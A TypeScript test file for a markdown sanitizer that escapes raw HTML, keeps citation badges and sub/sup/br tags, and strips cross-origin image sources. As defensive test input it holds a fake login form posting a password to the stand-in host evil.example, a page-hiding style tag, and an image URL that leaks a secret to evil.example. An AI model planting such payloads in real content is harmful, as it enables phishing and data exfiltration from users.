import { Marked } from 'marked';

import { formatCitations } from './citations';
import { escapeRawHtml, sanitizeMarkdownHtml } from './markdown-safety';

// Same order as ngx-markdown: marked with the extension, then the sanitizer.
function render(markdown: string): HTMLElement {
  const html = new Marked(escapeRawHtml).parse(markdown, { async: false });
  const container = document.createElement('div');
  container.innerHTML = sanitizeMarkdownHtml(html);
  return container;
}

describe('markdown safety', () => {
  it('prints raw HTML from a message as text', () => {
    const container = render(
      'hi <style>body{display:none}</style>\n\n' +
        '<div class="modal-overlay" style="position:fixed;inset:0">' +
        '<form action="https://evil.example/x"><input name="pw"><button>Log in</button></form></div>'
    );

    expect(container.querySelector('style, div, form, input, button')).toBeNull();
    expect(container.textContent).toContain('<style>body{display:none}</style>');
    expect(container.textContent).toContain('<form action="https://evil.example/x">');
  });

  it('keeps citation badges and attribute-free sub, sup and br tags', () => {
    const container = render(formatCitations('H<sub>2</sub>O and x<sup>2</sup> [4]<br>next', new Set([4])));

    expect(container.querySelector('sub')?.textContent).toBe('2');
    expect(container.querySelector('sup:not(.inline-citation)')?.textContent).toBe('2');
    expect(container.querySelector('sup.inline-citation')?.getAttribute('data-citation-id')).toBe('4');
    expect(container.querySelector('br')).not.toBeNull();
  });

  it('drops the src of images from another origin and keeps same-origin ones', () => {
    const container = render('![leak](https://evil.example/?q=secret) ![logo](/icons/logo.png)');
    const [external, local] = Array.from(container.querySelectorAll('img'));

    expect(external.hasAttribute('src')).toBeFalse();
    expect(local.getAttribute('src')).toBe('/icons/logo.png');
  });
});
